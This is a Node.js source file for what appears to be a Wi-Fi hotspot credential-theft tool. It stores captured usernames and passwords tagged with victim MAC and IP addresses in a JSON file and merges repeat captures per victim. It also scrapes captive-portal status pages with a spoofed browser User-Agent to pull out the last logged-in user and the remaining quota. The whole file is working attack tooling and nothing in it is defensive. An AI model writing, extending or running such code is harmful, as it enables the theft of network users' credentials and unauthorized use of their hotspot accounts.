const fs = require('fs');
const path = require('path');
const axios = require('axios');
const logger = require('../utils/logger');
const adapterStore = require('./adapter-store');

const DATA_FILE = path.join(__dirname, '..', '..', 'data', 'captured-credentials.json');

let credentials = [];

function ensureDataDir() {
  const dir = path.dirname(DATA_FILE);
  if (!fs.existsSync(dir)) {
    fs.mkdirSync(dir, { recursive: true });
  }
}

function loadStore() {
  try {
    ensureDataDir();
    if (fs.existsSync(DATA_FILE)) {
      const raw = fs.readFileSync(DATA_FILE, 'utf-8');
      credentials = JSON.parse(raw);
      if (!Array.isArray(credentials)) credentials = [];
    }
  } catch (err) {
    logger.error('Failed to load captured credentials', err.message);
    credentials = [];
  }
}

function saveStore() {
  try {
    ensureDataDir();
    fs.writeFileSync(DATA_FILE, JSON.stringify(credentials, null, 2), 'utf-8');
  } catch (err) {
    logger.error('Failed to save captured credentials', err.message);
  }
}

loadStore();

const credentialCapture = {
  getCredentials(limit = 100) {
    return credentials.slice(0, limit);
  },

  addCredential(username, extra = {}) {
    const tag = adapterStore.getAdapterTag();
    const adapter = extra.adapter || tag.adapter || '';
    const adapterMac = extra.adapterMac || tag.adapterMac || '';
    const mac = (extra.victimMac || '').toUpperCase();

    // دمج السجلات لنفس المستخدم بدل التكرار (حسب القيد: منع تكرار السجلات ودمج بيانات المستخدم)
    const existing = credentials.find(c =>
      c.username === username && (c.victimMac || '').toUpperCase() === mac
    );
    if (existing) {
      existing.captureCount = (existing.captureCount || 1) + 1;
      existing.lastSeenAt = new Date().toISOString();
      if (extra.domain) existing.domain = extra.domain;
      if (extra.password) existing.password = extra.password;
      if (extra.remainingBytes != null) existing.remainingBytes = extra.remainingBytes;
      if (extra.remainingTime != null) existing.remainingTime = extra.remainingTime;
      if (adapter) existing.adapter = adapter;
      if (adapterMac) existing.adapterMac = adapterMac;
      saveStore();
      logger.info(`Credential merged: ${username} (x${existing.captureCount}) [adapter: ${adapter || '-'}]`);
      return { isSuccess: true, value: existing, error: null, statusCode: 200 };
    }

    credentials.unshift({
      username,
      domain: extra.domain || '',
      password: extra.password || '',
      source: extra.source || 'manual',
      victimMac: extra.victimMac || '',
      victimIp: extra.victimIp || '',
      ssid: extra.ssid || '',
      gatewayIp: extra.gatewayIp || '',
      adapter,
      adapterMac,
      remainingBytes: extra.remainingBytes != null ? extra.remainingBytes : null,
      remainingTime: extra.remainingTime != null ? extra.remainingTime : null,
      bytesUsed: extra.bytesUsed != null ? extra.bytesUsed : null,
      ipAddress: extra.ipAddress || '',
      userAgent: extra.userAgent || '',
      captureCount: 1,
      capturedAt: new Date().toISOString(),
      lastSeenAt: new Date().toISOString(),
      forwardedToLogin: extra.forwardedToLogin || false,
      hotspotUrl: extra.hotspotUrl || '',
      extra: extra.extra || null,
    });

    if (credentials.length > 500) {
      credentials = credentials.slice(0, 500);
    }
    saveStore();
    logger.info(`Credential captured: ${username} [source: ${extra.source || 'manual'}] [adapter: ${adapter || '-'}]`);
    return { isSuccess: true, value: credentials[0], error: null, statusCode: 201 };
  },

  /**
   * خريطة lastuser لكل عنوان MAC: آخر مستخدم + عدد مرات اقتناصه من نفس MAC
   */
  getLastuserByMac() {
    const map = {};
    for (const c of credentials) {
      const mac = (c.victimMac || '').toUpperCase().replace(/-/g, ':');
      if (!mac) continue;
      if (!map[mac]) {
        map[mac] = { lastuser: c.username, count: 0, lastAt: c.capturedAt, adapter: c.adapter || '' };
      }
      map[mac].count += 1;
      if (c.adapter) map[mac].adapter = c.adapter;
    }
    return map;
  },

  // Build the list of candidate status URLs: the configured hotspot first,
  // then the well-known hotspot domains (m.net / h.net / s.net) so that
  // switching networks never breaks lastuser detection.
  buildStatusUrls(hotspotUrl, statusPath) {
    const list = [];
    const seen = new Set();
    const add = (u) => { if (u && !seen.has(u)) { seen.add(u); list.push(u); } };

    const rawPath = (statusPath && String(statusPath).trim()) || '/status';
    const path = rawPath.startsWith('/') ? rawPath : '/' + rawPath;

    let base = String(hotspotUrl || '').trim().replace(/\/index\.html$/i, '').replace(/\/+$/, '');
    if (base) {
      if (/\/(status|status\.html)$/i.test(base)) {
        add(base);
        add(base + '?var=x');
      } else {
        add(base + path);
        add(base + path + '?var=x');
        if (path !== '/status') add(base + '/status');
        add(base + '/status.html');
      }
    }

    ['http://m.net', 'http://www.h.net', 'http://s.net', 'http://s.gov'].forEach(host => {
      add(host + '/status');
    });

    return list;
  },

  async fetchLastuser(hotspotUrl, statusPath) {
    const candidates = this.buildStatusUrls(hotspotUrl, statusPath);
    if (candidates.length === 0) {
      return { isSuccess: false, value: null, error: 'No hotspot URL', tried: [], statusCode: 400 };
    }

    const tried = [];
    let lastError = null;
    let best = null;

    for (const url of candidates) {
      try {
        const resp = await axios.get(url, {
          timeout: 5000,
          maxRedirects: 5,
          validateStatus: () => true,
          headers: { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' },
        });
        const html = typeof resp.data === 'string' ? resp.data : JSON.stringify(resp.data);
        tried.push({ url, status: resp.status, size: html.length });
        if (!html || html.length < 20) continue;

        const parsed = this.extractStatus(html);
        if (parsed.lastuser) {
          return {
            isSuccess: true,
            value: { ...parsed, url, httpStatus: resp.status, htmlLength: html.length, tried },
            error: null,
            statusCode: 200,
          };
        }
        // Keep the biggest response as a diagnostic fallback
        if (!best || html.length > best.html.length) {
          best = { url, html, status: resp.status };
        }
      } catch (err) {
        lastError = err.message;
        tried.push({ url, error: err.message });
      }
    }

    if (best) {
      const parsed = this.extractStatus(best.html);
      return {
        isSuccess: true,
        value: {
          ...parsed,
          url: best.url,
          httpStatus: best.status,
          htmlLength: best.html.length,
          rawSnippet: best.html.replace(/\s+/g, ' ').slice(0, 400),
          tried,
        },
        error: null,
        statusCode: 200,
      };
    }

    return { isSuccess: false, value: null, error: lastError || 'No hotspot status page reachable', tried, statusCode: 200 };
  },

  extractStatus(html) {
    const lastuser = this.parseLastuser(html) || this.parseLastuserFromJson(html) || this.parseLastuserFromHtml(html);
    const bytes = this.parseVar(html, 'bytes');
    const time = this.parseVar(html, 'time');
    const sessionActive = !!(lastuser || html.includes('remain_bytes_total') || html.includes('تم تسجيل') || html.includes('status.html'));
    return { lastuser: lastuser || null, bytes, time, sessionActive };
  },

  parseLastuser(html) {
    if (!html) return null;
    const match = html.match(/var\s+lastuser\s*=\s*["']([^"']*)["']/);
    if (match && match[1]) return match[1];
    const alt = html.match(/var\s+(?:username|user|login|loginname|last_user)\s*=\s*["']([^"']+)["']/i);
    return alt ? alt[1] : null;
  },

  parseLastuserFromJson(html) {
    if (!html) return null;
    // Try JSONP: callback({...})
    const jsonpMatch = html.match(/[{]\s*"logged_in"\s*:\s*(?:true|false)\s*,\s*"username"\s*:\s*"([^"]+)"/s);
    if (jsonpMatch) return jsonpMatch[1];
    // Try raw JSON
    try {
      const parsed = JSON.parse(html);
      if (parsed.username) return parsed.username;
    } catch (_) {}
    // Fallback: generic "username"/"user" key anywhere in text
    const genericMatch = html.match(/"(?:username|user|login)"\s*:\s*"([^"]+)"/);
    return genericMatch ? genericMatch[1] : null;
  },

  parseLastuserFromHtml(html) {
    if (!html) return null;
    const patterns = [
      /id=["']username["'][^>]*>\s*([^<]+?)\s*</i,
      /name=["']username["'][^>]*\bvalue=["']([^"']+)["']/i,
      /value=["']([^"']+)["'][^>]*name=["']username["']/i,
      /class=["'][^"']*\busername\b[^"']*["'][^>]*>\s*([^<]+?)\s*</i,
      /id=["'](?:user|login|loginname)["'][^>]*>\s*([^<]+?)\s*</i,
      /(?:اسم\s*المستخدم|المستخدم|المشترك)\s*<\/[^>]+>\s*(?:<[^>]+>\s*)*([^<\s][^<]*?)\s*</i,
    ];
    for (const re of patterns) {
      const m = html.match(re);
      if (m && m[1]) {
        const val = m[1].trim();
        if (val && !/^(?:username|user|login|المستخدم|اسم المستخدم)$/i.test(val)) return val;
      }
    }
    return null;
  },

  parseVar(html, name) {
    if (!html) return null;
    const match = html.match(new RegExp(`var\\s+${name}\\s*=\\s*["']([^"']+)["']`));
    return match ? match[1] : null;
  },

  parseRemainingBytes(html) {
    const bytes = this.parseVar(html, 'bytes');
    if (bytes) return parseInt(bytes, 10);
    const match = html.match(/<div[^>]*remain_bytes_total[^>]*>([^<]*)</);
    return match ? match[1].trim() : null;
  },

  getStats() {
    return {
      total: credentials.length,
      uniqueUsers: [...new Set(credentials.map(c => c.username))].length,
      recentCount: credentials.filter(c => (Date.now() - new Date(c.capturedAt).getTime()) < 3600000).length,
      sources: [...new Set(credentials.map(c => c.source))],
    };
  },

  clear() {
    credentials = [];
    saveStore();
    return { isSuccess: true, value: null, error: null, statusCode: 200 };
  },
};

module.exports = credentialCapture;
